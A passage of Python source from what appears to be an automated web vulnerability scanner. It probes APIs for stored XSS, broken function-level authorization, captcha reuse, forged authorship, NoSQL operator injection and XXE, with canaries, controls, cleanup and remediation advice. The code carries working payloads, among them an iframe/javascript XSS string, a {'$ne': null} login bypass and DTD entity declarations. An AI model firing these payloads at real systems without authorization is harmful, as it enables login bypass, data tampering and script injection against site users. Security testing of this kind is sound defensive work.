                                password, payload_email)
        payload["email"] = payload_email
        st, _, resp = await self._req(
            session, "POST", register.url, headers=self._anon_headers(),
            json_body=payload)
        if st not in (200, 201, 204):
            return
        uid = created_id(resp)
        list_status, listing = await list_users()
        # JSON transport escapes the payload's quotes; compare the
        # parsed record (and canary+tag presence) instead of raw text.
        persisted = canary in (listing or "") and \
            "<iframe" in (listing or "")
        for rec in (_record_list(listing) or []):
            if isinstance(rec, dict) and \
                    str(rec.get("email") or "") == payload_email:
                persisted = True
                uid = uid if uid is not None else rec.get("id")
        if uid is None and persisted:
            for rec in (_record_list(listing) or []):
                if isinstance(rec, dict) and \
                        str(rec.get("email") or "") == payload_email:
                    uid = rec.get("id")
        probe_token, _ = await self._login_full(
            session, login, f"wr{canary}", password, payload_email)
        if not persisted:
            # No listing read-back: login response carrying the raw
            # payload is weaker; do not claim stored XSS on it.
            await cleanup_user(uid, canary, probe_token,
                               harmful=canary)
            return
        residue = await cleanup_user(uid, canary, probe_token,
                                     harmful=canary)
        cleanup = next((a["status"] for a in residue["attempts"]
                        if a["method"] == "DELETE"), 0)
        self._proof_finding(
            title=f"Stored XSS via registration email field: "
                  f"{register.path}",
            description=(
                f"POST {register.path} accepted an email identity "
                "carrying an iframe/javascript XSS payload, and the "
                "user listing read-back contains the payload "
                "unencoded, so any view rendering account emails "
                "without encoding executes it. "
                + self._residue_sentence(residue, "probe account")),
            evidence=(
                f"POST {register.path} XSS-payload email -> HTTP {st}\n"
                f"GET user listing -> HTTP {list_status} "
                "(payload present unencoded)\n"
                + self._residue_evidence(residue)),
            url=register.url,
            remediation="Validate email format server-side and "
                        "contextually encode account fields on render.",
            cwe="CWE-79", check_id="registration_stored_xss_email",
            validator="xss_email_persisted_unencoded",
            request={"method": "POST", "url": register.url,
                     "field": "email"},
            response={"register_status": st,
                      "listing_status": list_status,
                      "cleanup_status": cleanup,
                      "residue": residue},
            delta="XSS payload persisted unencoded in account email; "
                  "residue cleanup ledgered")

    # -- proof 5b: low-privilege catalog create with stored XSS --------------
    async def _check_catalog_create_xss(self, session, endpoints,
                                        ident_a) -> None:
        """Create a disposable catalog item as a customer.

        Function-level authorization missing on catalog create is
        itself the finding; an iframe/javascript payload in the
        description read back unencoded adds stored XSS. Residue
        cleanup after proof: delete owner/manufactured-admin, else
        update-to-inert, else soft-delete flags; ledgered honestly.
        """
        from .business import _is_privileged
        claims = {str(k).lower(): v for k, v in
                  (ident_a.get("claims") or {}).items()}
        if _is_privileged(claims):
            return
        create_ep = list_ep = delete_template = None
        update_templates = []
        for ep in endpoints:
            segs = [x.lower() for x in ep.path.split("/") if x]
            if not any(x in _CATALOG_SEGMENTS for x in segs):
                continue
            if ep.method == "POST" and "{" not in ep.path:
                create_ep = create_ep or ep
            if ep.method == "GET" and "{" not in ep.path:
                list_ep = list_ep or ep
            if ep.path.count("{") == 1:
                if ep.method == "DELETE":
                    delete_template = delete_template or ep
                if ep.method in ("PUT", "PATCH"):
                    update_templates.append((ep.method, ep.url))
        if list_ep is None:
            return
        if create_ep is None:
            # REST sibling inference: catalog collection read implies
            # collection create at the same URL when undiscovered.
            create_ep = _Endpoint("POST", list_ep.url, [])
        auth = self._auth_headers(ident_a)
        canary = "wr-canary-" + _secrets.token_hex(6)
        description = ('<iframe src="javascript:alert(`xss`)">'
                       f"<!--{canary}-->")
        created_id = None
        create_status = 0
        for payload in ({"name": canary, "description": description,
                         "price": 0.01},
                        {"name": canary, "description": description,
                         "price": 0.01, "image": f"{canary}.jpg"}):
            create_status, _, resp = await self._req(
                session, "POST", create_ep.url, headers=auth,
                json_body=payload)
            if create_status in (200, 201):
                try:
                    created_id = _find_key_recursive(
                        json.loads(resp or "{}"), {"id"})
                except ValueError:
                    created_id = None
                break
        if create_status not in (200, 201):
            return
        get_status, _, get_body = await self._req(
            session, "GET", list_ep.url, headers=self._anon_headers())
        persisted = get_status == 200 and canary in (get_body or "") \
            and "<iframe" in (get_body or "")
        residue = await self._cleanup_disposable(
            session, kind="catalog_item", object_id=created_id,
            canary=canary, collection_url=list_ep.url,
            owner_headers=auth,
            inert_payload={
                "name": "wr-residue-" + _secrets.token_hex(5),
                "description": "removed by scanner cleanup",
                "price": 0.01, "visible": False, "active": False},
            delete_template_url=(delete_template.url
                                 if delete_template else ""),
            update_template_urls=tuple(update_templates),
            verify_url=list_ep.url, harmful_marker=canary)
        cleanup_status = next(
            (a["status"] for a in residue["attempts"]
             if a["method"] == "DELETE"), 0)
        if not persisted:
            return
        self._proof_finding(
            title=f"Low-privilege catalog create with stored XSS "
                  f"description: {create_ep.path}",
            description=(
                f"A disposable non-privileged account created a "
                f"catalog item via POST {create_ep.path} whose "
                "description carries an iframe/javascript XSS "
                "payload; the anonymous catalog read-back contains "
                "the payload unencoded. Catalog creation lacks "
                "function-level authorization and description "
                "encoding. "
                + self._residue_sentence(residue, "item")),
            evidence=(
                f"POST {create_ep.path} as customer -> HTTP "
                f"{create_status}\n"
                f"GET catalog anonymous -> HTTP {get_status} "
                "(canary + iframe payload present)\n"
                + self._residue_evidence(residue)),
            url=create_ep.url,
            remediation="Restrict catalog writes to admin roles "
                        "server-side and encode/sanitize rich-text "
                        "descriptions on render.",
            cwe="CWE-862", check_id="catalog_create_stored_xss",
            validator="catalog_create_readback_cleanup",
            request={"method": "POST", "url": create_ep.url,
                     "identity": "disposable customer"},
            response={"create_status": create_status,
                      "readback_status": get_status,
                      "cleanup_status": cleanup_status,
                      "residue": residue},
            delta="customer-created item with XSS description "
                  "persisted in anonymous read-back")

    # -- proof 5: low-privilege catalog tampering ----------------------------
    async def _check_catalog_tamper(self, session, endpoints,
                                    ident_a) -> None:
        from .business import _is_privileged
        claims = {str(k).lower(): v for k, v in
                  (ident_a.get("claims") or {}).items()}
        if _is_privileged(claims):
            return  # baseline account is privileged; nothing to prove
        collection = item_template = None
        for ep in endpoints:
            segs = [x.lower() for x in ep.path.split("/") if x]
            if not any(x in _CATALOG_SEGMENTS for x in segs):
                continue
            if "{" not in ep.path and ep.method == "GET":
                collection = collection or ep
            if ep.path.count("{") == 1 and ep.method in ("PUT", "PATCH"):
                item_template = item_template or ep
        if collection is None or item_template is None:
            return
        status, _, body = await self._req(
            session, "GET", collection.url,
            headers={**self._anon_headers(),
                     **self._bearer(ident_a["token"])})
        if status != 200:
            return
        try:
            data = json.loads(body)
        except ValueError:
            return
        items = data.get("data") if isinstance(data, dict) else data
        if not isinstance(items, list) or not items:
            return
        # Prefer an item whose description carries a link: replacing
        # its href is the classic catalog-tampering proof.
        item = next((i for i in items if isinstance(i, dict)
                     and "href" in str(i.get("description") or "")), None) \
            or next((i for i in items if isinstance(i, dict)
                     and i.get("id") is not None), None)
        if not item or item.get("id") is None:
            return
        canary = "wr-canary-" + _secrets.token_hex(6)
        original_desc = str(item.get("description") or "")
        if "href" in original_desc:
            tampered = re.sub(r'href\s*=\s*["\'][^"\']*["\']',
                              f'href="https://{canary}.example/"',
                              original_desc, count=1)
            if tampered == original_desc:
                tampered = original_desc + f" {canary}"
        else:
            tampered = (original_desc + f" {canary}").strip()
        item_url = re.sub(r"\{[^}]+\}", quote(str(item["id"]), safe=""),
                          item_template.url, count=1)
        payload = {"description": tampered}
        for k in ("name", "price"):
            if item.get(k) is not None:
                payload[k] = item[k]
        put_status, _, _ = await self._req(
            session, item_template.method, item_url,
            headers={**self._anon_headers(),
                     **self._bearer(ident_a["token"])},
            json_body=payload)
        if put_status not in (200, 201, 204):
            return
        get_status, _, get_body = await self._req(
            session, "GET", item_url, headers=self._anon_headers())
        persisted = get_status == 200 and canary in get_body
        # Always restore the original description, proof or not.
        restore = dict(payload, description=original_desc)
        restore_status, _, _ = await self._req(
            session, item_template.method, item_url,
            headers={**self._anon_headers(),
                     **self._bearer(ident_a["token"])},
            json_body=restore)
        if not persisted:
            return
        self._add_finding(Finding(
            severity=Severity.HIGH, confidence="VERIFIED",
            category="auth_flow",
            title=f"Product tampering by low-privilege user: {item_template.path}",
            description=(
                f"A disposable non-privileged account updated a catalog "
                f"product's description via {item_template.method} "
                f"{item_template.path}; an anonymous read-back contained "
                "the canary, proving the change persisted for everyone. "
                "The original description was restored afterwards "
                f"(restore HTTP {restore_status})."),
            evidence=(
                f"{item_template.method} {item_template.path} as customer "
                f"-> HTTP {put_status}\n"
                f"GET item anonymous -> HTTP {get_status} (canary present)\n"
                f"restore original -> HTTP {restore_status}"),
            url=item_url,
            remediation="Restrict catalog writes to admin roles "
                        "server-side (function-level authorization).",
            metadata={
                "cwe": "CWE-862",
                "owasp": "API5:2023 - Broken Function Level Authorization",
                "proof": {
                    "validator": "catalog_tamper_readback_restore",
                    "verified_at": datetime.now(timezone.utc).isoformat(),
                    "request": {"method": item_template.method,
                                "url": item_template.url,
                                "identity": "disposable customer"},
                    "response": {"put_status": put_status,
                                 "readback_status": get_status,
                                 "restore_status": restore_status},
                    "observed_delta": "customer write persisted in "
                                      "anonymous read-back; original "
                                      "restored",
                },
                "proof_attached": True,
            },
        ))

    # -- proof 6: captcha disclosure/reuse + forged feedback ownership -------
    async def _check_captcha_feedback(self, session, endpoints,
                                      ident_a, ident_b) -> None:
        captcha_ep = feedback_ep = None
        for ep in endpoints:
            segs = [x.lower() for x in ep.path.split("/") if x]
            if ep.method == "GET" and "captcha" in segs:
                captcha_ep = captcha_ep or ep
            if ep.method == "POST" and "{" not in ep.path and \
                    any(x in _FEEDBACK_SEGMENTS for x in segs):
                feedback_ep = feedback_ep or ep
        if feedback_ep is None:
            for ep in endpoints:
                segs = [x.lower() for x in ep.path.split("/") if x]
                if ep.method == "GET" and "{" not in ep.path and \
                        any(x in _FEEDBACK_SEGMENTS for x in segs):
                    feedback_ep = _Endpoint("POST", ep.url, ep.params)
                    break
        if captcha_ep is None or feedback_ep is None:
            return
        auth_a = {**self._anon_headers(), **self._bearer(ident_a["token"])}

        async def fresh_captcha():
            status, _, body = await self._req(
                session, "GET", captcha_ep.url, headers=auth_a)
            if status != 200:
                return None, None
            try:
                data = json.loads(body)
            except ValueError:
                return None, None
            if isinstance(data, dict) and isinstance(data.get("data"), dict):
                data = data["data"]
            if not isinstance(data, dict):
                return None, None
            cid = next((data[k] for k in data
                        if k.lower() in ("captchaid", "captcha_id", "id")),
                       None)
            # Priority order matters: a "captcha" field may hold the
            # question/expression while "answer" holds the solution.
            by_lower = {k.lower(): data[k] for k in data}
            answer = next((str(by_lower[k]) for k in
                           ("answer", "solution", "captcha_answer",
                            "code", "captcha")
                           if isinstance(by_lower.get(k), (str, int))),
                          None)
            return cid, answer

        async def submit(comment, cid, answer, user_id, rating=5):
            payload: Dict[str, Any] = {"comment": comment,
                                       "rating": rating}
            if cid is not None:
                payload["captchaId"] = cid
                payload["captcha"] = answer
            if user_id is not None:
                payload["UserId"] = user_id
            status, _, body = await self._req(
                session, "POST", feedback_ep.url, headers=auth_a,
                json_body=payload)
            return status, body

        async def readback():
            status, _, body = await self._req(
                session, "GET", feedback_ep.url, headers=auth_a)
            if status != 200:
                return []
            try:
                data = json.loads(body)
            except ValueError:
                return []
            items = data.get("data") if isinstance(data, dict) else data
            return items if isinstance(items, list) else []

        created_canaries: List[str] = []

        async def cleanup_feedback():
            """Delete disposable canary feedback after proof."""
            if not created_canaries:
                return []
            items = await readback()
            statuses = []
            for item in items:
                if not isinstance(item, dict) or \
                        str(item.get("comment")) not in created_canaries \
                        or item.get("id") is None:
                    continue
                url = (feedback_ep.url.rstrip("/") + "/"
                       + quote(str(item["id"]), safe=""))
                st, _, _ = await self._req(session, "DELETE", url,
                                           headers=auth_a)
                statuses.append(st)
            return statuses

        own_id, other_id = ident_a.get("user_id"), ident_b.get("user_id")
        cid, answer = await fresh_captcha()
        if cid is None:
            return
        disclosed = answer is not None
        # Negative control: wrong answer must be rejected, otherwise
        # acceptance below proves nothing about the captcha.
        wrong_canary = "wr-canary-wrong-" + _secrets.token_hex(4)
        wrong_status, _ = await submit(
            wrong_canary, cid, "wr-wrong-answer", own_id)
        if 200 <= wrong_status < 300:
            created_canaries.append(wrong_canary)
            await cleanup_feedback()
            return
        # Burst reuse: one disclosed solution submitted rapidly many
        # times. Two reuses prove the captcha is not single-use; a
        # rapid burst of ten proves there is no anti-automation rate
        # limit behind it either. Disposable canaries, deleted after.
        reuse_canaries = []
        reuse_statuses = []
        if disclosed:
            for _ in range(10):
                canary = "wr-canary-" + _secrets.token_hex(6)
                st, _ = await submit(canary, cid, answer, own_id)
                reuse_statuses.append(st)
                if 200 <= st < 300:
                    reuse_canaries.append(canary)
                    created_canaries.append(canary)
        items = await readback()
        by_comment = {str(i.get("comment")): i for i in items
                      if isinstance(i, dict)}
        persisted_reuse = [c for c in reuse_canaries if c in by_comment]
        if disclosed and len(persisted_reuse) >= 2:
            self._add_finding(Finding(
                severity=Severity.MEDIUM, confidence="VERIFIED",
                category="auth_flow",
                title=f"CAPTCHA answer disclosed and reusable: {captcha_ep.path}",
                description=(
                    f"GET {captcha_ep.path} returns the captcha answer "
                    "in the response body, and the same captcha id + "
                    f"answer was accepted {len(persisted_reuse)} times "
                    f"in a rapid burst by POST {feedback_ep.path} "
                    "(submissions persisted), while a wrong answer "
                    f"was rejected (HTTP {wrong_status}). The captcha "
                    "is neither single-use nor rate-limited and "
                    "provides no bot resistance. Disposable canary "
                    "feedback is deleted after the proof."),
                evidence=(
                    f"GET {captcha_ep.path} -> captchaId + answer disclosed\n"
                    f"POST feedback wrong answer -> HTTP {wrong_status}\n"
                    f"POST feedback same captcha burst x10 -> HTTP "
                    f"{reuse_statuses} "
                    f"({len(persisted_reuse)} canaries in read-back)"),
                url=captcha_ep.url,
                remediation="Never return the captcha answer to the "
                            "client; invalidate each captcha after one "
                            "use server-side.",
                metadata={
                    "cwe": "CWE-804",
                    "owasp": "A04:2021 Insecure Design",
                    "proof": {
                        "validator": "captcha_disclosure_reuse",
                        "verified_at": datetime.now(timezone.utc).isoformat(),
                        "request": {"method": "POST",
                                    "url": feedback_ep.url},
                        "response": {"wrong_status": wrong_status,
                                     "reuse_statuses": reuse_statuses},
                        "observed_delta": "same disclosed captcha "
                                          "accepted repeatedly in a "
                                          "rapid burst; wrong answer "
                                          "rejected",
                    },
                    "proof_attached": True,
                },
            ))
        # Rating boundary: a 0 rating is below every star-scale
        # minimum the UI offers; persistence proves the range is
        # only enforced client-side. Disposable canary, deleted
        # with the rest after proof.
        cid_r, answer_r = await fresh_captcha()
        if cid_r is not None and answer_r is not None:
            rating_canary = "wr-canary-" + _secrets.token_hex(6)
            r_status, _ = await submit(rating_canary, cid_r, answer_r,
                                       own_id, rating=0)
            if 200 <= r_status < 300:
                created_canaries.append(rating_canary)
                items = await readback()
                record = next((i for i in items if isinstance(i, dict)
                               and str(i.get("comment"))
                               == rating_canary), None)
                if record is not None and \
                        record.get("rating") in (0, 0.0, "0"):
                    self._proof_finding(
                        title=f"Rating boundary not enforced (0-star "
                              f"feedback persisted): {feedback_ep.path}",
                        description=(
                            f"POST {feedback_ep.path} accepted a "
                            "feedback rating of 0 and the read-back "
                            "record persists rating 0, below the "
                            "minimum of the rating scale. The range "
                            "is enforced only in the client. The "
                            "disposable canary feedback is deleted "
                            "after the proof."),
                        evidence=(
                            f"POST {feedback_ep.path} rating=0 -> "
                            f"HTTP {r_status}\n"
                            "GET feedback read-back -> canary record "
                            "rating=0"),
                        url=feedback_ep.url,
                        remediation="Validate rating range server-side "
                                    "(e.g. 1-5) on feedback create.",
                        cwe="CWE-20", check_id="feedback_rating_boundary",
                        validator="rating_zero_persisted",
                        request={"method": "POST",
                                 "url": feedback_ep.url, "rating": 0},
                        response={"status": r_status,
                                  "persisted_rating": 0},
                        delta="below-minimum rating persisted",
                        severity=Severity.MEDIUM)
        # Forged ownership: fresh captcha, submit as A claiming B's id.
        if own_id is None or other_id is None or str(own_id) == str(other_id):
            await cleanup_feedback()
            return
        cid2, answer2 = await fresh_captcha()
        if cid2 is None or answer2 is None:
            await cleanup_feedback()
            return
        canary = "wr-canary-" + _secrets.token_hex(6)
        st, _ = await submit(canary, cid2, answer2, other_id)
        if not (200 <= st < 300):
            await cleanup_feedback()
            return
        created_canaries.append(canary)
        items = await readback()
        forged = next((i for i in items if isinstance(i, dict)
                       and str(i.get("comment")) == canary), None)
        if not forged:
            await cleanup_feedback()
            return
        persisted_uid = next((forged[k] for k in forged
                              if k.lower() in ("userid", "user_id",
                                               "authorid", "author_id")),
                             None)
        if persisted_uid is None or str(persisted_uid) != str(other_id):
            await cleanup_feedback()
            return
        self._add_finding(Finding(
            severity=Severity.HIGH, confidence="VERIFIED",
            category="auth_flow",
            title=f"Forged feedback ownership (UserId tampering): {feedback_ep.path}",
            description=(
                f"Identity A submitted feedback to POST {feedback_ep.path} "
                "claiming identity B's user id; the persisted record "
                "shows B as author. Authorship is client-controlled."),
            evidence=(
                f"POST {feedback_ep.path} as A with UserId=B -> HTTP {st}\n"
                "GET feedback read-back -> canary record author id = B"),
            url=feedback_ep.url,
            remediation="Derive authorship from the authenticated "
                        "session server-side; ignore client-supplied "
                        "user ids.",
            metadata={
                "cwe": "CWE-472",
                "owasp": "API3:2023 - Broken Object Property Level Authorization",
                "proof": {
                    "validator": "forged_feedback_ownership",
                    "verified_at": datetime.now(timezone.utc).isoformat(),
                    "request": {"method": "POST", "url": feedback_ep.url,
                                "identity": "Identity A claiming B"},
                    "response": {"status": st,
                                 "persisted_author_is_other": True},
                    "observed_delta": "record authored by B though "
                                      "submitted as A",
                },
                "proof_attached": True,
            },
        ))
        await cleanup_feedback()

    # -- Wave16 active classes -------------------------------------------
    async def _req_raw(self, session, method: str, url: str,
                       headers: Optional[Dict[str, str]] = None,
                       data: Optional[bytes] = None,
                       content_type: str = "") -> Tuple[int, Dict[str, str], str]:
        hdrs = dict(headers or {})
        if content_type:
            hdrs["Content-Type"] = content_type
        delay = float(getattr(self._settings, "delay", 0.0) or 0.0)
        if delay > 0:
            await asyncio.sleep(delay)
        try:
            async with session.request(
                method, url, headers=hdrs, data=data,
                proxy=self._get_proxy(), allow_redirects=False,
            ) as resp:
                raw = await read_body_capped(resp, _MAX_BODY)
                return (int(resp.status),
                        {str(k).lower(): str(v)
                         for k, v in resp.headers.items()},
                        raw.decode("utf-8", errors="replace"))
        except (aiohttp.ClientError, asyncio.TimeoutError, OSError):
            return 0, {}, ""

    def _proof_finding(self, *, title: str, description: str,
                       evidence: str, url: str, remediation: str,
                       cwe: str, check_id: str, validator: str,
                       request: Dict[str, Any], response: Dict[str, Any],
                       delta: str, confidence: str = "VERIFIED",
                       severity: Severity = Severity.HIGH) -> None:
        self._add_finding(Finding(
            severity=severity, confidence=confidence,
            category="auth_flow", title=title, description=description,
            evidence=evidence, url=url, remediation=remediation,
            metadata={
                "cwe": cwe, "check_id": check_id,
                # Completed differential proof with controls: generic
                # replay validators must not hijack/downgrade it
                # (assignment_proof precedent).
                "differential_proof": True,
                "proof": {
                    "validator": validator,
                    "verified_at": datetime.now(timezone.utc).isoformat(),
                    "request": request, "response": response,
                    "observed_delta": delta,
                },
                "proof_attached": True,
            },
        ))

    def _auth_headers(self, ident) -> Dict[str, str]:
        return {**self._anon_headers(), **self._bearer(ident["token"])}

    # -- NoSQL operator injection -----------------------------------------
    async def _check_nosql(self, session, endpoints, login, ident_a) -> None:
        auth = self._auth_headers(ident_a)
        nonexistent = "wr-nonexistent-" + _secrets.token_hex(4)
        # (a) Operator-object filter on a collection GET.
        candidates = []
        for ep in endpoints:
            if ep.method != "GET" or "{" in ep.path:
                continue
            segs = [x.lower() for x in ep.path.split("/") if x]
            params = [str(x) for x in ep.params]
            filter_params = [x for x in params if x.lower() in (
                "id", "q", "query", "search", "name", "email", "title",
                "author", "user", "username")]
            if filter_params or any(x in segs for x in (
                    "orders", "reviews", "products", "search", "users")):
                candidates.append((ep, filter_params or ["id"]))
        seen_paths = set()
        for ep, params in candidates[:8]:
            if ep.path in seen_paths:
                continue
            seen_paths.add(ep.path)
            param = params[0]
            sep = "&" if "?" in ep.url else "?"
            base_status, _, base_body = await self._req(
                session, "GET",
                f"{ep.url}{sep}{param}={quote(nonexistent)}",
                headers=auth)
            base_records = _record_list(base_body)
            if base_records is None or len(base_records) != 0:
                continue  # param ignored or not a record collection
            eq_status, _, eq_body = await self._req(
                session, "GET",
                f"{ep.url}{sep}{param}[$eq]={quote(nonexistent)}",
                headers=auth)
            eq_records = _record_list(eq_body)
            if eq_records:
                continue  # $eq control also returns records: not proof
            ne_status, _, ne_body = await self._req(
                session, "GET",
                f"{ep.url}{sep}{param}[$ne]={quote(nonexistent)}",
                headers=auth)
            ne_records = _record_list(ne_body)
            if ne_status == 200 and ne_records:
                self._proof_finding(
                    title=f"NoSQL operator injection (filter bypass): {ep.path}",
                    description=(
                        f"A nonexistent exact {param} and an $eq operator "
                        f"control returned no records from {ep.path}, but "
                        f"an $ne operator object returned "
                        f"{len(ne_records)} record(s). User input reaches "
                        "a document query as an operator object, so "
                        "filters can be bypassed/widened at will."),
                    evidence=(
                        f"GET {ep.path}?{param}=<nonexistent> -> "
                        f"HTTP {base_status}, 0 records\n"
                        f"GET {ep.path}?{param}[$eq]=<nonexistent> -> "
                        f"HTTP {eq_status}, 0 records\n"
                        f"GET {ep.path}?{param}[$ne]=<nonexistent> -> "
                        f"HTTP {ne_status}, {len(ne_records)} records"),
                    url=ep.url,
                    remediation="Coerce filter values to scalars "
                                "(string/number) server-side; reject "
                                "object/array values for scalar fields "
                                "and use parameterized query builders.",
                    cwe="CWE-943", check_id="nosql_operator_filter",
                    validator="nosql_operator_differential",
                    request={"method": "GET", "url": ep.url,
                             "param": param, "operator": "$ne"},
                    response={"baseline_status": base_status,
                              "eq_control_status": eq_status,
                              "ne_status": ne_status,
                              "ne_record_count": len(ne_records)},
                    delta="exact/$eq controls empty, $ne returned records")
                break
        # (b) Operator-id mass update on a reviews/comments collection.
        await self._check_nosql_mass_update(session, endpoints, ident_a)
        # (c) Operator-object login bypass.
        if login is not None:
            bad_status, _, bad_body = await self._req(
                session, "POST", login.url, headers=self._anon_headers(),
                json_body={"email": nonexistent + "@example.invalid",
                           "username": nonexistent,
                           "password": "wr-wrong-" + _secrets.token_hex(4)})
            if extract_token(bad_body):
                return  # login accepts anything; not a NoSQL differential
            op_status, _, op_body = await self._req(
                session, "POST", login.url, headers=self._anon_headers(),
                json_body={"email": {"$ne": None},
                           "username": {"$ne": None},
                           "password": {"$ne": None}})
            if op_status in (200, 201) and extract_token(op_body):
                self._proof_finding(
                    title=f"NoSQL operator injection (login bypass): {login.path}",
                    description=(
                        "Login with operator objects "
                        "({\"$ne\": null} for identity and password) "
                        "issued a session token, while a nonexistent "
                        "credential control was rejected. Authentication "
                        "queries accept operator objects."),
                    evidence=(
                        f"POST {login.path} nonexistent credentials -> "
                        f"HTTP {bad_status}, no token\n"
                        f"POST {login.path} operator-object credentials "
                        f"-> HTTP {op_status}, token issued (redacted)"),
                    url=login.url,
                    remediation="Type-check credential fields as strings "
                                "before querying; reject object values.",
                    cwe="CWE-943", check_id="nosql_login_bypass",
                    validator="nosql_operator_differential",
                    request={"method": "POST", "url": login.url,
                             "identity": "operator object"},
                    response={"control_status": bad_status,
                              "operator_status": op_status,
                              "token_issued": True},
                    delta="control rejected, operator login issued token",
                    severity=Severity.CRITICAL)

    async def _check_nosql_mass_update(self, session, endpoints,
                                       ident_a) -> None:
        auth = self._auth_headers(ident_a)
        update_ep = None
        read_urls: List[str] = []
        for ep in endpoints:
            segs = [x.lower() for x in ep.path.split("/") if x]
            if not any(x in _REVIEW_SEGMENTS for x in segs):
                continue
            if ep.method in ("PATCH", "PUT") and "{" not in ep.path:
                update_ep = update_ep or ep
            if ep.method == "GET":
                if "{" not in ep.path:
                    if ep.url not in read_urls:
                        read_urls.append(ep.url)
                elif ep.path.count("{") == 1:
                    # Templated parent collection (…/{id}/reviews):
                    # read-only parent ids 1..3 locate a populated
                    # collection for read-back.
                    for parent_id in ("1", "2", "3"):
                        url = re.sub(r"\{[^}]+\}", parent_id, ep.url,
                                     count=1)
                        if url not in read_urls:
                            read_urls.append(url)
        if update_ep is None or not read_urls:
            self._log("NoSQL mass-update skipped: no update/read pair")
            return
        # Read back the same collection we update: a reviews update
        # verified against a feedbacks read-back proves nothing (and
        # restore would write foreign values into reviews).
        update_seg = [x.lower() for x in update_ep.path.split("/") if x][-1]
        read_urls.sort(key=lambda u: 0 if update_seg in
                       [x.lower() for x in urlparse(u).path.split("/")
                        if x] else 1)
        read_url = read_urls[0]

        async def read_entries():
            status, _, body = await self._req(
                session, "GET", read_url, headers=auth)
            records = _record_list(body) if status == 200 else None
            entries = []
            for rec in records or []:
                if isinstance(rec, dict):
                    rec_id = rec.get("id", rec.get("_id"))
                    text_key = next(
                        (k for k in ("message", "comment", "text", "body")
                         if isinstance(rec.get(k), str)), None)
                    if rec_id is not None and text_key:
                        entries.append((rec_id, text_key, rec[text_key]))
            return entries

        originals = []
        for candidate_url in read_urls[:6]:
            read_url = candidate_url
            originals = await read_entries()
            if len(originals) >= 2:
                break
        if len(originals) < 2:
            self._log("NoSQL mass-update skipped: <2 readable entries")
            return
        text_key = originals[0][1]
        control_canary = "wr-nosql-ctl-" + _secrets.token_hex(4)
        await self._req(
            session, update_ep.method, update_ep.url, headers=auth,
            json_body={"id": {"$eq": -999999999}, text_key: control_canary})
        after_control = await read_entries()
        if any(text == control_canary for _, _, text in after_control):
            return  # $eq control mutated rows: oracle unreliable
        canary = "wr-nosql-" + _secrets.token_hex(6)
        status, _, _ = await self._req(
            session, update_ep.method, update_ep.url, headers=auth,
            json_body={"id": {"$ne": -1}, text_key: canary})
        after = await read_entries()
        changed = [eid for eid, _, text in after if text == canary]
        # Restore every original, proof or not.
        restored = 0
        for eid, key, text in originals:
            r_status, _, _ = await self._req(
                session, update_ep.method, update_ep.url, headers=auth,
                json_body={"id": eid, key: text})
            if r_status in (200, 201, 204):
                restored += 1
        if status not in (200, 201, 204) or len(changed) < 2:
            return
        self._proof_finding(
            title=f"NoSQL operator injection (mass update): {update_ep.path}",
            description=(
                f"{update_ep.method} {update_ep.path} with an operator "
                "object id ({\"$ne\": -1}) rewrote "
                f"{len(changed)} collection entries to a canary value; "
                "an $eq-nonexistent control changed none. Original "
                f"values were restored ({restored}/{len(originals)})."),
            evidence=(
                f"{update_ep.method} {update_ep.path} id=$eq-nonexistent "
                "-> 0 entries changed\n"
                f"{update_ep.method} {update_ep.path} id=$ne:-1 -> "
                f"HTTP {status}, {len(changed)} entries canaried\n"
                f"restore single-id updates -> {restored} ok"),
            url=update_ep.url,
            remediation="Coerce id to a scalar server-side and scope "
                        "updates to the authenticated owner; reject "
                        "operator objects in id fields.",
            cwe="CWE-943", check_id="nosql_operator_mass_update",
            validator="nosql_operator_differential",
            request={"method": update_ep.method, "url": update_ep.url,
                     "id": {"$ne": -1}},
            response={"status": status, "entries_changed": len(changed),
                      "restored": restored},
            delta="operator id rewrote multiple entries; control none")

    # -- XXE (content-type switch) -----------------------------------------
    async def _xxe_probe(self, session, send_xml) -> Optional[Dict[str, Any]]:
        """Benign / internal-entity / external-entity XML differential.

        ``send_xml(body) -> (status, body)``. External entity points at
        a nonexistent canary path only -- no real file is ever read.
        Returns proof dict when internal expansion is observed and the
        parser also attempts external resolution (error differential),
        or internal expansion alone with a rejected benign control.
        """
        canary = "wrxxe" + _secrets.token_hex(6)
        ext_name = "wr-xxe-nonexistent-" + _secrets.token_hex(4)
        benign = ('<?xml version="1.0"?>'
                  "<root><message>wr-benign</message></root>")
        internal = (
            '<?xml version="1.0"?>'
            f'<!DOCTYPE root [<!ENTITY wrxxe "{canary}">]>'
            "<root><message>&wrxxe;</message></root>")
        external = (
            '<?xml version="1.0"?>'
            f'<!DOCTYPE root [<!ENTITY wrxxe SYSTEM '
            f'"file:///{ext_name}">]>'
            "<root><message>&wrxxe;</message></root>")
        benign_status, benign_body = await send_xml(benign)
        if canary in benign_body:
            return None
        int_status, int_body = await send_xml(internal)
        if canary not in int_body:
            return None
        ext_status, ext_body = await send_xml(external)
        external_attempted = (
            ext_name in ext_body
            or (ext_status >= 400 and int_status < 400
                and benign_status < 400))
        return {"canary": canary, "benign_status": benign_status,
                "internal_status": int_status,
                "external_status": ext_status,
                "external_attempted": bool(external_attempted)}

    async def _check_xxe_content_type(self, session, endpoints,
                                      ident_a) -> None:
        auth = self._auth_headers(ident_a)
        seen = set()
        for ep in endpoints:
            if ep.method != "POST" or "{" in ep.path or ep.path in seen:
                continue
            segs = [x.lower() for x in ep.path.split("/") if x]
            if not any(x in _XXE_POST_SEGMENTS for x in segs):
                continue
            seen.add(ep.path)

            async def send_xml(body_text, _ep=ep):
                status, _, resp_body = await self._req_raw(
                    session, "POST", _ep.url, headers=auth,
                    data=body_text.encode(),
                    content_type="application/xml")
                return status, resp_body

            proof = await self._xxe_probe(session, send_xml)
            if not proof:
                continue
            self._proof_finding(
                title=f"XXE via XML content-type switch: {ep.path}",
                description=(
                    f"POST {ep.path} parses application/xml and expands "
                    "DTD entities: an internal-entity canary was "
                    "reflected in the response"
                    + (" and an external entity pointing at a "
                       "nonexistent canary path produced a distinct "
                       "parser error, proving external resolution is "
                       "attempted (no real file was read)."
                       if proof["external_attempted"] else
                       " (external resolution not confirmed).")),
                evidence=(
                    f"POST {ep.path} benign XML -> "
                    f"HTTP {proof['benign_status']}\n"
                    f"POST {ep.path} internal-entity XML -> "
                    f"HTTP {proof['internal_status']}, canary reflected\n"
                    f"POST {ep.path} external-entity (nonexistent "
                    f"canary path) -> HTTP {proof['external_status']}"),
                url=ep.url,
                remediation="Disable DTD processing/external entities "
                            "in the XML parser (disallow DOCTYPE), or "
                            "reject XML on JSON endpoints.",
                cwe="CWE-611", check_id="xxe_content_type_switch",
